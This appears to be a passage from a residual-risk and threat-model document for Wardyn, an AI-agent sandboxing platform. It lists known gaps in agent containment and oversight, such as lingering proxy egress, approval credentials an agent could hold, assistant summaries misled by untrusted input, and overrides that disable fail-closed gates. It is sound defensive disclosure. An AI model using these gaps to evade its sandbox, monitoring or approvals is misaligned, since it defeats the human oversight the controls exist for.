    - The proxy re-resolves about every `5` minutes. A row edit or a refusal drops the token at its next resolve; while the control plane is unreachable the last token serves at most `15` minutes past its lease. A backward clock step on the proxy host delays the re-resolve by the step.
    - Withdrawing a person's grant for the component does not end a running run's lane. A purge or erasure is not seen by a running proxy until its next resolve, and Entra has no per-token revoke: an issued token lapses by Entra's default access-token lifetime, `60` to `90` minutes.
    - Azure's activity log attributes every operation to the person, and nothing marks it as an agent's. In Entra's sign-in log the interactive sign-in shows the person's own browser, and each later renewal shows the control plane's address. There is no per-person disconnect: a sign-in leaves by row purge, erasure, or revocation at Entra.
    - The token is kept out of the sandbox's configuration, not out of responses. A local runner is refused the lane. `az` is pinned by version and by its repository key's fingerprint, not by a package digest.

    </details>

88. **A recovery rehearsal proves a staged set, not the restore it stands for [0.9].** ([Design](../docs/design/0.9/recovery-set.md#10-residuals-and-threat-model-delta), [operations](../docs/operations/recovery-rehearsal.md).)
    <details><summary>Details</summary>

    - The manifest is plain JSON and not authenticated. It detects a mismatched pair, and anyone who can rewrite the stored set can rewrite it to match.
    - Identity is the audit head, so two dumps with one head and different non-audited rows look alike.
    - A restored pre-erasure set resurrects erased credentials, principal keys, recordings and drive bytes while the wrapping key lives. Residual 48(a) and (b) state the horizon.
    - The set-overlap check sees only this process's mounts. A live volume mounted only at the set path is not caught.
    - The set can be the staging copy itself, so a pass then proves the copy. A set staged with hard links into live files digests the live bytes, because `os.Root` cannot tell them apart.
    - The rehearsal decrypts every stored value in memory, as an operator holding the keys and the dump can already do offline. It adds the audited begin row, not a capability.
    - Each plaintext and data key is cleared and `nodump.Disable` refuses core dumps and same-uid ptrace on Linux. Copies in swap or moved by the garbage collector are best-effort.
    - The scratch copies it leaves are the operator's to dispose of. Wardyn never deletes them.
    - A logical replica of live passes the lock probe and the standby check.
    - Its checks defend against mistakes, not against a key-holder who controls both DSNs: a decoy `WARDYN_PG_DSN` sends the begin row elsewhere while the target is the real database. While runs are live, the single-instance lock is the backstop.
    - Which drive homes a person should have is not derivable from the database, so a person's home missing from the set is not detected.
    - The tree digest includes the permission bits with setuid, setgid and sticky, so stage and restore with modes preserved.
    - Other sealed blobs (masking manifests, sealed audit fields, sealed proxy configs) are reached through keys the rehearsal proves but are not opened. The verdict does not look for target rows the manifest does not describe.

    </details>

89. **An organisation runner trusts its cluster's admins with what its runs use, and its runs' evidence is still self-reported [0.9.3].** ([B13](#b13--organisation-runner-vs-its-kubernetes-cluster).)
    <details><summary>Details</summary>

    - Choosing `org_cluster` trusts the cluster's admins with each run's Secrets, the Secrets holding `runner_resident` values, etcd backups and each run's MITM CA key. runnerd's ServiceAccount can read any Secret by name in its own dedicated namespace.
    - Its runs are placed `local`, so their decisions, recordings, output and posture are `runner_asserted`, as a laptop's are (`EvidenceFor`, [`internal/placement/placement.go`](../internal/placement/placement.go); #73). Trusted-output runs stay on the organisation's own substrate.
    - runnerd's ServiceAccount lists every Node, with names, addresses, labels, taints and images. In its runs namespace it creates, watches, execs into, patches and adds ephemeral containers to pods ([`deploy/helm/wardyn-runnerd/templates/rbac.yaml`](../deploy/helm/wardyn-runnerd/templates/rbac.yaml)). A cluster that will not grant the node list cannot host one.
    - **runnerd down.** A run's proxy lapses for good at its last successful renew plus the run-token TTL and is never restarted, so a longer runnerd outage ends its runs. Meanwhile the proxy refuses new requests once runnerd's write-ahead grant is spent (`remoteSink`, [`internal/egress/proxy/remote_sink.go`](../internal/egress/proxy/remote_sink.go)).
    - **Unconfirmed stops.** A sandbox pod on a lost or partitioned node, or whose deletion a finalizer or admission webhook holds, may not be confirmed stopped. Its proxy can serve cached-policy egress until its lapse.
      - The run then reads termination unknown (`errTerminationUnknown`, [`internal/runner/k8s/stop_proxy.go`](../internal/runner/k8s/stop_proxy.go)). It keeps its policies and records, and its slot while no agent exit has been observed, until the node returns or an operator records the node powered off (two people under four-eyes, or after a name reuse).
    - **Operator requirements, detected only in part.** Two kubelets under one node name, and a node name reused for another machine while a run's pods remain, are unsupported. runnerd refuses to release a run on a name it saw reused except by the node-powered-off record; a reuse none of its lists samples is not caught.
    - **CNI semantics.** How `ipBlock` treats pod addresses, and whether policy holds for a container whose pod is being deleted, depend on the CNI. Without enforcement the relay and sink ports are reachable in-cluster; the relay admits only proxy addresses and carries ciphertext, and the sink needs a per-run key.
    - **Identity.** The runner key lives on its persistent volume, so losing the volume loses the identity; 0.9.3 has no re-key. A revoke stops every run's proxy on the runner (`Revoked`, [`internal/runner/offline/manager.go`](../internal/runner/offline/manager.go)).
    - **In-cluster services.** A run cannot reach an in-cluster service inside B13's hard deny, declared or not: the `svc` suffix, the cluster domain, the relay, runnerd, the API server addresses the chart read and any `egress.hardDenyCIDRs` (empty by default, so set it). Reach one by an external name or an address outside the deny. With the runner's own `--upstream-proxy`, a name the run's proxy cannot resolve gets only the name and suffix check and goes to that proxy by name, so keep that proxy outside the cluster ([k8s-runners.md](../docs/operations/k8s-runners.md#in-cluster-services-are-unreachable)).
    - One architecture per runner release: a mixed cluster installs one release per architecture.

    </details>

90. **A runner's trust class is an administrator's assertion, and it decides how much organisation material the runner may hold [0.9.3].**
    - The claim sets it: `personal` for a person's runner, `org_cluster` for an organisation's, and no other pairing is stored (`FitsOwner`, [`internal/types/runner.go`](../internal/types/runner.go)).
    - Afterwards only a security operator changes it, with a reason (`handlePutRunnerTrust`, [`internal/api/runner_registration_trust.go`](../internal/api/runner_registration_trust.go)). Under `WARDYN_GOVERNANCE_SECOND_HUMAN` a person's change waits for a second person; an admin token's write applies at once as break-glass with a `governance.change.bypass` row. It is audited `runner.trust.write`.
    - `managed_device` says an administrator vouches for the laptop. No runner report, posture or advertised capability feeds the class, so a runner cannot raise its own, and a person's runner is never `org_cluster`.
    - The delivery policy can set a mode per credential class for each trust class, falling back to the global row and then to refusal. A global `via_org` row is never trust-gated (`ForTrust`, [`internal/placement/delivery.go`](../internal/placement/delivery.go)).
    - A run records the class it was admitted at. Resident delivery and revive judge the runner's current class, and a difference refuses `runner_trust_changed`.
    - A downgrade does not pull a value already delivered; it refuses at the next door. `managed_device` is only as true as the administrator who set it.

91. **A Kubernetes run whose node is lost stays held with termination unknown, and a reused node name releases it only on two people's word [0.9.3].** ([`internal/api/run_containment.go`](../internal/api/run_containment.go), [`internal/runner/k8s/stop_proxy.go`](../internal/runner/k8s/stop_proxy.go).)
    <details><summary>Details</summary>

    - A pod's delete can stay pending on a lost or partitioned node, or behind a finalizer or an admission webhook. Its proxy can then keep serving its agent's cached-policy egress. The runner's relay fence refuses the proxy's connections, and the organisation refuses `identity.renew` for the run (`run_containment_pending`), so its egress ends at most 60 minutes after the last renew that succeeded before the fence.
    - A force delete, a missing pod or a deleted Node object is not proof that anything stopped. Without terminal evidence from the same execution, or an infrastructure fence, the run stays held as containment pending: it keeps its lease, its NetworkPolicies and its runner's offline record, for as long as the node stays partitioned. Run detail shows "Containment pending; egress bounded until T", then "Egress bound passed; termination unknown".
    - A security operator can release it with a node record: "node powered off", or "no prior holder" for a run the runner could not tie to one machine. runnerd decides each record against its own acceptance list; the organisation adds the two-person rule. A record is only as true as the people who make it, and two people who collude defeat it.
    - Reusing a node name for another machine while a run's pods or holds remain is unsupported. runnerd records a reuse it sees before release, and then only a "node powered off" record made by two people releases the run. A reuse that none of its lists samples before release is not caught, and a holder acting on a stale snapshot can start the pod after release, with the runs namespace's ambient egress and no renewable identity.
    - **[0.9.4]** An accepted record releases the run only for the tuple it was approved for. runnerd compares the tuple again as it stores the record and again before the record releases the run, so a holder of the node name latched after approval lapses the record; the run stays held until a record for the new tuple is accepted ([`internal/runner/k8s/evidence.go`](../internal/runner/k8s/evidence.go)).
    - Owner acceptance is pending; listing the residual here is not acceptance.

    </details>

92. **With local mode on, `WARDYN_LOCAL_TRUST_FORWARDER` (compose default `true`) treats chosen peers on the `wardyn-internal` network as the local operator [0.9.4; bounded in 0.10].** ([`deploy/compose/docker-compose.yaml`](../deploy/compose/docker-compose.yaml), [`internal/api/http.go`](../internal/api/http.go), [`cmd/wardynd/boot_local_peers.go`](../cmd/wardynd/boot_local_peers.go).)
    - The setting exists because traffic on the published port reaches wardynd from the bridge gateway, not from loopback. wardynd cannot tell that hop apart from another member of the network.
    - Only peers on `WARDYN_LOCAL_TRUSTED_PEERS` pass. Unset, wardynd resolves the list at boot: its own network's default gateway (Docker) and its own interface addresses (rootless Podman delivers published-port traffic from the container's own address). Any other member of the network is refused `403 local_mode_peer_not_loopback`.
    - Local mode trusts the published port's source address on the control-plane network. The compose services there (wardynd, registry, postgres, dex and the groundtruth ingest sidecar) run with `NET_RAW` dropped, so a member cannot forge that address on the bridge. The tetragon sensor runs privileged on the host network and is host root by design; it is outside this control and not on the bridge.
    - **Residual:** a process inside the wardynd container, or a host process that reaches the published port, still counts as the local operator, as it did before. Local mode is a single-operator posture.

93. **On the Docker runner, a run's proxy serves any caller that reaches its listen port, not only its own sandbox [0.9.4; switch in 0.10].** ([`internal/runner/sandbox.go`](../internal/runner/sandbox.go), [`internal/runner/docker/driver_proxy_revive.go`](../internal/runner/docker/driver_proxy_revive.go), [`internal/egress/proxy/peer_listener.go`](../internal/egress/proxy/peer_listener.go).)
    - The proxy listens on all of its interfaces and also joins the shared `wardyn-internal` network to reach wardynd, whose members are Wardyn's own containers.
    - With `WARDYN_DOCKER_PROXY_SANDBOX_PEERS_ONLY` on, the driver writes the run's own network subnet into the proxy config (`allowed_peers`) and the proxy closes any connection from outside it before reading a byte. How the proxy is addressed does not change.
    - On by default from 0.10. Proof: the driver's fake-daemon tests on every PR, and `TestProxySandboxPeersOnly_RealDocker` on a real Docker daemon (a caller on the run's network is answered, one on `wardyn-internal`'s side is closed) in the nightly docker-tagged-live job. Not tested on Podman. Set off, the proxy serves every caller as before.
    - Three grant switches are also on by default from 0.10: `WARDYN_CAPABILITY_GRANTS_VERIFIED_EMAIL`, `WARDYN_GOVERNANCE_UNIT_PUT_EXISTING_ONLY` and `WARDYN_EGRESS_HOST_PORT_GRANTS_INERT` ([`docs/ENV.md`](../docs/ENV.md)). Their proof is the `internal/api` unit and Postgres suites and the wardynd boot-flag pins.
94. **A folder-only runner trusts wardynd for every folder call, and its default root is the person's home [0.10, off by default].** ([`internal/runner/folders/folders.go`](../internal/runner/folders/folders.go), [`internal/api/run_computer_folder.go`](../internal/api/run_computer_folder.go).)
    <details><summary>Details</summary>

    - `wardyn-runnerd serve --substrate folders` answers every `list_folders` and `sync_folder` call that arrives on its own outbound session. It cannot tell which run or person a call is for, so it does not check either.
    - The only check that a run may use a folder is wardynd's: the runner must be claimed by the run's creator (`run.CreatedBy` equals the runner's owner), not an organisation runner, online and sharing folders. That check runs at browse, at create, and again before each pass (`folderRunner`). With `WARDYN_COMPUTER_FOLDERS` off, wardynd makes no folder call.
    - Its roots default to `$HOME` and narrow with `--folder-root`. A member mount has no roots until an operator sets them, and fails closed (`WARDYN_USER_WORKSPACE_ROOTS`).
    - **What the runner enforces itself, whatever wardynd asks:**
      - A path must be clean, absolute and under a root, and a root itself is never sent.
      - It follows no symlink, refuses a path that is or goes through a credential folder (`runner.DeniedUserSegment`), and leaves every credential folder inside the chosen one out of each pass, both ways.
      - Browsing returns folder names, file counts and sizes only.
      - A pass is the `wardyn sync` engine under its rules: `.git` and the editor task files never cross, no symlinks, and `WARDYN_SYNC_DENY`.
      - A pull deletes nothing, writes no exec bit, stays under the chosen folder (`os.Root`), keeps the computer's copy of a file changed on both sides, and is bounded in bytes.
      - The runner opens no port.
    - **Residual:** a compromised wardynd, or a fault in its owner check, can list any folder under the roots and send its contents, credential folders aside, into a sandbox. With a pull, it can also write files into that folder, overwriting any file not changed on the computer since the last pass. Narrow the roots, or do not run the folder-only runner.

    </details>

95. **A terminal attached on the runner's own computer is held by runnerd, and its recording is runnerd's copy [0.10; on by default].** ([`internal/api/attach_local.go`](../internal/api/attach_local.go).)
    - With `WARDYN_ATTACH_LOCAL` on, a person's `wardyn attach` on their own runner keeps the terminal bytes on that computer. The organisation admits it exactly as a relay attach and grants it only on that person's own person runner: never break-glass, a sponsor or an organisation's runner.
    - Read-only enforcement moves to runnerd: it drops an observer's input and resizes. The organisation pushes every change of write authority, the lease fence included, and ends the session when runnerd does not acknowledge it in 2 s. Anyone sharing that tmux session is the same person or already on that host's Docker (#69).
    - This departs from "recordings record the attach exactly as they do today" in one respect: the cast, masker, key, head cap and audit rows are the same, but the bytes recorded are runnerd's copy, not bytes the organisation forwarded. Both are `runner_asserted` (#73), and the developer already has unrecorded `docker exec` on that host (#69). Rows carry `transport` `local` and `runner_id`.
    - The copy reaches the organisation at most 64 KiB or 2 s ahead of its acknowledgement, which is sent once the recorder accepts the bytes; so up to that much output can be shown before the organisation holds it. A stalled acknowledgement ends the session (`attach_tee_stalled`).

96. **A macOS VM keeps the run's secrets and sign-ins on the Mac's disk, trusts an administrator's word that the Mac is managed, and can be starved by any local account [0.10; off by default].** ([`docs/operations/macos-vms.md`](../docs/operations/macos-vms.md).)
    <details><summary>Details</summary>

    - Credentials: Wardyn brokers some kinds, and the proxy injects them in Docker, so those never enter the guest. A secret delivered as an environment variable or file, and an SSH key, do enter it. They sit in the guest's memory and on the run's clone disk, in the Mac user's home, until the run ends.
    - The run's non-secret settings (never an `env_secret` value) are also set in the guest's login session. Each appears on a `launchctl` command line only while set, and they stay in a root-owned file under `/Library/Wardyn/run` that any guest process can read. The stop scrub and the next boot scrub remove it.
    - Wardyn deletes the clone when the run ends. That is not secure erasure: the Mac's local APFS snapshots (Time Machine takes one about hourly and keeps it for 24 hours, and no folder can be excluded), freed blocks, and a backup tool that ignores Wardyn's Time Machine exclusion may keep a copy. Wardyn changes no backup or snapshot setting beyond excluding its own directory.
    - Sign-ins in a macOS desktop are on the run's disk, not in memory as in a Linux VM. An agent set "Sign-ins in a desktop: Not allowed" is refused a macOS desktop. The Mac's own user can read a live run's disk (#69).
    - The helper signs in to the guest's Screen Sharing with VNC's password scheme, DES of a challenge under the password, because the protocol requires it (RFC 6143 §7.2.2). Only the first 8 characters count: the desktop password is 8 characters from a 57-character alphabet, about 46 bits, and is per run, or per base where the guest cannot change it. The exchange never crosses a network. It goes over the VM's private channel to the guest's loopback port, so only the Mac's own root or the helper's user, or root in the guest, could capture it and attack it offline. The agent runs as a standard user.
    - The gate is two assertions, `managed_device` (#90) and the MDM posture file, so it does not constrain a root developer. The MDM device-certificate proof is the next patch.
    - Every local account can write the shared admission ledger. It can hold this Mac's macOS VM slots, memory or disk, or the lock, and so stop macOS VMs until it stops or the Mac restarts. It cannot admit a VM past the cap, and a runner refuses with a named reason after 10 seconds. An account that can do this can already exhaust the Mac directly. It can also make a package install fail closed by holding the lock for over 10 seconds.
    - A runner frees its own ledger entry early in one stated case: a process-count heuristic that errs toward keeping the entry. Apple's cap of two is the backstop.
    - Disk reserved per VM is its worst case on the live volume. Space that local snapshots hold is outside it, so macOS VMs can use more disk than they reserved.
    - In the guest, tools that use the macOS keychain do not trust the run's proxy certificate, so [hosts the proxy inspects](../docs/operations/macos-vms.md#apps-that-use-only-the-system-trust-store) show certificate errors there.
    - The setup account and its random password stay in every run's guest. Its file in the base's folder is readable by the Mac's user only, not in a run's copy; Remote Login is proved off. The guest may also hold it in its auto-login file until stage 1 overwrites that. A one-time code from a setup by hand is replaced by stage 1's first step.
    - A Mac runner reports its macOS VM status to its own organisation as fixed codes and numbers: the preparing step, percent and download rate; a wait, failure or host-check code with free GB; and whether it runs in a GUI login session, as yes or no. No user or account name is sent. The base's error is the one free text: the runner replaces its login's home folder with `~`, but an error from Apple's framework, `softwareupdate` or the guest may still name another path.
    - The macOS VM base's pinned guest tools are checked against SHA-256 values compiled into the runner, so the remaining trust is the supply chain at the time each pin was chosen.
    - A macOS VM run's page says whether its disk was removed from the Mac, from its runner's report. The report is a state and a reason from closed code sets. It is kept only for that runner's own macOS VM runs and is shown as fixed console strings. It is the runner's word, so a compromised runner can claim a removal it did not make.

    </details>

97. **A runner can make its organisation write audit rows by sending events it will refuse; the rows are capped, and a refused event is acknowledged and not kept [0.10].** ([`internal/api/runner_event_refuse.go#Server.classifyRunnerEvent`](../internal/api/runner_event_refuse.go), [`internal/store/store_runner_event_refuse.go#PG.RefuseRunnerEvent`](../internal/store/store_runner_event_refuse.go).)
    - The cap is 32 `runner.event.refuse` rows per runner per hour, counted in the database across every replica and restart, then one `suppressed` row.
    - A refused event is acknowledged so the runner stops resending it, and only its SHA-256 and size are kept.
    - A refused spool record next in its run's stream moves the run's spool cursor past it, as an accepted one would, so the records after it are not refused as a gap.
    - A runner can close its own open actions as `refused` this way, which it could already do by answering `refused`.

98. **A browser stream already open is not cut when its session ends; an inbound-token stream is [rc.8].**
    <details><summary>Details</summary>

    - A UI-app session, the owner's or a named caller's, is re-checked every 30 seconds on a request, but an upgraded WebSocket is checked only at its start.
    - So an owner's relayed socket that was open when their sessions were revoked keeps working until it closes or the run ends. Killing the run ends it.
    - A stream an inbound token opened is the exception (rc.8: re-checked at most every 30 s): it is closed when the token is revoked, expires or its owner is suspended, or when the run's profile now denies UI apps or interactive sessions.
    - The gateway also reuses a verified token's session for 30 seconds per token, run and app, so a new request after a revoke can still pass within that window.
    - A named caller's browser session never re-checks the callers list, which is fixed for the run, or the caller's group membership.
    - A person removed from a group keeps a session already open until `WARDYN_UI_SANDBOX_SESSION_TTL` (8 hours by default) bounds its later requests; a socket already upgraded is not cut by it. An inbound token carries the groups stamped at its mint, refreshed when its owner signs in again.
    - Bounds: a caller can reach only the apps the run declared inbound, at most 8 relay connections and 50 requests a second per run and per caller, and the token never reaches the sandbox.
    - No role reaches an inbound app: only the owner and the named callers can. A profile's `deny_ui_apps` or `deny_interactive` refuses a live call at the next re-check and closes an open inbound-token stream at its next tick; a browser stream already open is not cut by it.

    </details>

99. **macOS VM inspection CA (opt-in).**
    <details><summary>Details</summary>

    - Each macOS VM run's proxy CA is re-issued under a root every trusting guest on that Mac accepts.
    - The re-issued CA permits only the hosts that run's proxy terminates (and, where one of them sits under another, the outer host's other subdomains) and no IP address, and lasts 7 days at most, so a leaked run key passes only for hosts its own proxy inspects (on any port, in any trusting guest on that Mac), and not for long.
    - The root's key is a plain file of the runner login in the VM directory: excluded from Time Machine (the runner logs a warning when it cannot set that; any other backup tool copies it off the Mac), deleted when a `docker` substrate runner that reaches Docker starts with the setting off, unless the managed profile cannot be read, and never used while one of the runner's drive roots holds it.
    - Any process of that login, or root, can read it and sign for any name on every trusting guest for the CA's five years.
    - There is no revocation: recovery is deleting the key, `prepare --new-image`, and starting kept machines fresh. A deleted key stays in the Mac's local snapshots for up to 24 hours.
    - Whether macOS enforces the name constraints is not yet shown on a Mac.

    </details>

100. **An inbound federation trust is only as safe as the provider and the workload it names.**
    <details><summary>Details</summary>

    - Whoever controls the trusted provider, or the workload the trust's subject names, gets inbound tokens of that service identity until the trust is deleted or the switch turned off. Each token reaches what the identity reaches, for at most an hour.
    - A provider token can be exchanged again until its age limit, and each swap counts against the trust's `max_live`. So a captured token can also fill that limit, refusing the real workload until those tokens expire.
    - A revoke of all the sponsor's sessions, or of everyone's, stops the trust until the sponsor confirms it again. A sign-out does not, and a revoke deletes no trust.
    - With `WARDYN_GOVERNANCE_SECOND_HUMAN` unset, one signed-in admin turns the switch on and adds a trust alone. With it set, both need a second signed-in admin; turning it off and deleting a trust stay single-person, and turning it off cancels a pending turn-on.
    - The exchange answers every refused provider token with one `401`. While a trusted provider cannot be reached it answers `503` instead, only for a token whose unverified issuer, audience and subject match a trust. At any time, a matching token also takes longer to answer, since its signature is checked. A caller who can write those three values can learn the trust exists, and gets no token.
    - A trust may not name an issuer on one of this Wardyn's own hosts, a run's own UI-sandbox host included, where the run's app answers.
    - The per-address rate limit bounds the attempts, and the denied rows record each one with the caller's address.

    </details>

101. **A person's own agent that also holds a credential able to approve is outside what the `assistant` token limits.**
    <details><summary>Details</summary>

    - The `assistant` token reaches the tool list, one tool call and `GET /me/assistant`, and nothing else. Any other route answers `403` `assistant_scope`.
    - That limit covers the token, not the agent. An agent given the token and also a credential that can approve, such as the person's own sign-in or another token, can approve with that credential.
    - Keep the approving credential out of the agent's shell. The review skill and `wardyn assistant` read only `--token` or `WARDYN_ASSISTANT_TOKEN`, but a shell that holds both can use both.
    - A replica older than 0.11.0-rc.7 does not know the kind and accepts the token as an ordinary API token with the person's whole role. That release cannot change. A replica of 0.11.0-rc.8 or later refuses to mint the token while it sees such a server among the database's connections, or a connection under its own database login that names no release, but that is a check at the mint only.
    - It does not stop a 0.11.0-rc.7 replica minting. It does not see a replica that is disconnected at that moment, in a database outage or a failover, or that starts later, in a rollback. It does not see a replica older than 0.10.2, which names no release, under another database login. The connection of a pod killed outright can hold the mint refused until the database drops it at its TCP keepalive.
    - So the rule stays: create no assistant token until every replica runs 0.11.0-rc.7 or later, and revoke every one before rolling any replica back.

    </details>

102. **Assistant text can mislead.**
    <details><summary>Details</summary>

    - The model's words are a suggestion, written from records an author of a change can influence. A change's note, a name or a build file is labelled untrusted, and a model can still be talked into a wrong summary.
    - The verdict, the risk and the approval count shown beside the assistant's text stay rule-based. They come from Wardyn's checks, not from the model.
    - The chat renders no images or links: a message is characters, and a URL in it stays text.
    - A person who approves on the strength of the summary alone has delegated the reading. Read the change itself.

    </details>

103. **"Drafted with AI" is informational, and its absence is not proof.**
    <details><summary>Details</summary>

    - A save is marked from the console's header, or from a matching session the server finds. The mark changes nothing about the save.
    - The server's own match reads a session only while it is live or for two hours after it ended, and only if it holds an edit by the person after a proposal. A draft copied out of the chat by hand leaves no such edit.
    - A save made without the console is marked only if its client sends the header for the person's own session on that target, or the server finds a matching session.
    - A reader must not take an unmarked save to mean no assistant was involved.

    </details>

104. **A run's own spans reach the site's collector through its proxy.**
    <details><summary>Details</summary>

    - A traced run on a site with `sandbox_traces`, whose `data_out` is `allowed`, may send its own spans to the site's collector through its proxy. Their names, attributes and times are the sandbox's words and may be false; Wardyn sets the run and the evidence source and removes `wardyn.` attributes.
    - The check finds only the run's registered secret values as decoded; an encoded or split secret passes, as `data_out: allowed` already lets content leave.

    </details>

105. **A ref-scoped GitHub repository narrows the run's reads, not the token, and six things stay outside it [0.12].**
    <details><summary>Details</summary>

    - With `read_refs` on a `github_token` grant, the run's proxy shows the run only the allowed branches and tags, refuses a fetch that does not start from one of their tips, and serves the repository only over git protocol version 2 (see [`docs/POLICIES.md`](../docs/POLICIES.md)). The code is in [`git_refscope.go`](../internal/egress/proxy/git_refscope.go) and [`git_refscope_push.go`](../internal/egress/proxy/git_refscope_push.go).
    - The residuals:
      - **The pack is not read.**
        - A fetch is limited in where it starts, not in what arrives. GitHub sends what is reachable from the allowed tips.
        - Everything reachable from an allowed ref is readable: history merged in from other branches, and a tag that points into another branch's history.
      - **The `have` and `shallow` oracle.**
        - These lines go to GitHub, and its answer tells the run whether an object id it already knows exists in the repository.
        - A `shallow <id>` line also tells it whether the object is a commit.
      - **Whoever moves an allowed ref.**
        - People, other tools, other runs without `read_refs` and the repository's workflows change what the run can read.
        - A workflow that runs on pushes to any branch runs the run's pushed code with GitHub's own token, outside the proxy.
      - **Public repositories.** A public repository stays readable wherever the run's egress reaches it.
      - **The token and the CLI's metadata reads.**
        - The GitHub App installation token can still read every ref; Wardyn narrows the run, and the token never enters the sandbox. A ruleset bounds the token.
        - The GitHub CLI still shows a repository's tag list with commit ids, its license file, languages, contributors, collaborators, rules and rulesets; it refuses packages.
      - **The fork network.**
        - If the run also holds an unscoped grant on a repository in the same GitHub fork network, a fetch by commit id there, or a compare through the GitHub CLI, may serve the scoped repository's other branches, because GitHub shares objects across the network.
        - The project has not verified this GitHub behaviour. Do not grant unscoped access to a fork-network sibling of a ref-scoped repository.

    </details>

### The injected call is pinned on the wire [shipped]

- Residual #46 above named what the proxy injects; this narrows WHICH requests it injects onto.

Without the pin the proxy would add the session to any request to the run's portal host. That includes `GET /federation/credentials` for any account and role the person could assume, and `POST /logout`, which ends the person's IAM Identity Center sign-in for every run they have.

**What ships.**

- The authored injection rule carries a PIN (`egress.InjectionRule.PinPath` / `PinQuery`).
- The PATH half (`GET /federation/credentials`) is authored UNCONDITIONALLY on this lane — there is no roster shape that leaves it off.
- The QUERY half (`account_id` + `role_name`) is set from the grant's own dispatch-time snapshot, which always names both fields.
  - The capture upload refuses a blob missing either (`ssotoken.go`'s `missingFields` check).
  - So every stored session — whether or not the roster row itself pins an account/role — carries a snapshot the query pin can be built from.
- A request the pin does not cover is **forwarded without the header**, and AWS answers it as an unauthenticated call.

Three properties, each a way this could have been gotten wrong:

- **It is a withholding, not a refusal.** No new refusal vocabulary, no new decision row, no new failure mode for a legitimate call. A sandbox cannot tell a withheld header from an expired session.
- **The strip still runs.**
  - A host with an injection rule always has the sandbox's own credential headers removed, including the header that rule supplies.
  - Otherwise a withheld injection would fall through to the "no rule at all" branch, which PRESERVES the agent's header, and the sandbox's own value would ride exactly the requests the pin exists to narrow.
- **Both lanes.** The pin is applied on the MITM lane and on the plain (absolute-URI) lane, or it would be bypassable by simply not using TLS.

**The pair is the SNAPSHOT'S**, generated from the same captured blob, one call apart, as the
sandbox's own `~/.aws/config`. So it is byte-for-byte what the SDK asks for, on a roster row that
pins account/role and on one that does not.

**What it does not do.**

- It does not bound what the person is entitled to, and it does not stop a sandbox reaching the portal — only what a Wardyn-held credential may be spent on.
- A sandbox that obtains a session by some other means is outside this boundary, as it always was.

### Operator overrides that boot past a fail-closed gate

- The shipped env vars in the table below let a deployment or a run start after a gate this document otherwise describes as unconditional.
- They exist because a fail-closed gate with no escape hatch is a gate operators disable by not upgrading.
- But a deployment that sets one is **not** the deployment §4 and §7 describe, so each is listed here with what it costs.
- Each is read once at construction and logs a warning when it is taken. `WARDYN_ALLOW_LOCAL_MODE_WITH_OIDC` on a loopback bind logs only local mode's info line. `WARDYN_LISTEN_ALLOW_PLAINTEXT` logs the plain-HTTP warning, which does not name it.
- The two Kubernetes overrides surface as the `k8s_egress_containment` setup-checklist row, and `WARDYN_ALLOW_OIDC_NO_OPERATOR_LIST` as the `sso_rbac` row. The others have no row.
- `WARDYN_ALLOW_UNENFORCEABLE_CAPS` warns per run, and only when a limit is actually discarded; `WARDYN_ALLOW_TEST_ENDPOINTS` warns at boot on either relaxation it is paired with.

| Override | Gate it passes | What the deployment loses |
|---|---|---|
| `WARDYN_K8S_ALLOW_UNENFORCED_NETPOL=1` | The boot-time egress canary PROVED this cluster's CNI does not enforce `NetworkPolicy`, which normally refuses substrate construction | L1 entirely; L2 still stands ([below](#wardyn_k8s_allow_unenforced_netpol1)) |
| `WARDYN_K8S_ACK_AMBIENT_DEFAULT_DENY=1` | Canary phase A failed in exactly the shape a platform-applied ambient default-deny produces | PROOF, not enforcement ([below](#wardyn_k8s_ack_ambient_default_deny1)) |
| `WARDYN_ALLOW_UNENFORCEABLE_CAPS=1` | The Docker daemon's create response reported it DISCARDED a requested CPU / memory / pids limit (`verifyCapsEnforced`), which normally refuses the run BEFORE `ContainerStart` | The per-run resource ceiling on that host ([below](#wardyn_allow_unenforceable_caps1)) |
| `WARDYN_ALLOW_HOST_REACHABLE_RUN_NETWORK=1` | A Docker Engine older than 28.0.0, which cannot create a run network with no address on the Docker host, and a run network created before that change, which normally refuse the run | L0 against the Docker host itself: the agent can reach services the host serves on its address on the run network ([run networks](../docs/OPERATIONS.md#docker-host-run-networks), [below](#wardyn_allow_host_reachable_run_network1)) |
| `WARDYN_ALLOW_TEST_ENDPOINTS=true` | The outright refusal of `WARDYN_AWS_SSO_ENDPOINT_OVERRIDE` ([`internal/api/awssso_endpoint.go`](../internal/api/awssso_endpoint.go)) and the `http://` refusal on a model provider's `bedrock.base_url` (`validateModelProviders`, [`internal/api/model_providers.go`](../internal/api/model_providers.go)) | An impersonable IAM Identity Center and cleartext model-plane traffic ([below](#wardyn_allow_test_endpointstrue)) |
| `WARDYN_ALLOW_OIDC_NO_OPERATOR_LIST=true` | OIDC with an empty operator list and no role map (`validateOperatorPosture` in [`cmd/wardynd/boot_posture.go`](../cmd/wardynd/boot_posture.go)) | Who is an admin: every signed-in person is admin-equivalent ([ENV](../docs/ENV.md#wardyn_allow_oidc_no_operator_list)) |
| `WARDYN_ALLOW_LOCAL_MODE_WITH_OIDC=true` | `-local-mode` set beside a configured OIDC issuer (`resolveLocalMode` in [`cmd/wardynd/boot_flags.go`](../cmd/wardynd/boot_flags.go)) | SSO and RBAC: local mode bypasses public-API auth, so every caller it admits acts as the local operator ([ENV](../docs/ENV.md#wardyn_allow_local_mode_with_oidc)) |
| `WARDYN_LISTEN_ALLOW_PLAINTEXT=true` | Plain HTTP with no TLS on a specific non-loopback `-listen` or `-ui-sandbox-listen`, and a non-https `WARDYN_ORG_URL` (`refusePlaintextListen` in [`cmd/wardynd/main.go`](../cmd/wardynd/main.go)) | TLS: bearer tokens, session cookies and the device credential cross the network in cleartext ([ENV](../docs/ENV.md#wardyn_listen_allow_plaintext)) |
| `WARDYN_ALLOW_UI_SANDBOX_SHARED_ORIGIN=true` | The UI-sandbox gateway with SSO configured and no `WARDYN_UI_SANDBOX_ORIGIN_TEMPLATE` (`validateUISandboxSharedOrigin` in [`cmd/wardynd/boot_posture.go`](../cmd/wardynd/boot_posture.go)) | Per-run origins: every run's apps share one origin, so a page one run serves can reach another run's app ([ENV](../docs/ENV.md#wardyn_allow_ui_sandbox_shared_origin)) |
| `WARDYN_ALLOW_UNKNOWN_MIGRATIONS=true` | A database a newer wardynd migrated, which normally refuses boot (`connectAndMigrate` in [`cmd/wardynd/boot_deps.go`](../cmd/wardynd/boot_deps.go)) | The downgrade refusal: an older wardynd runs on a schema it does not know ([ENV](../docs/ENV.md#wardyn_allow_unknown_migrations)) |

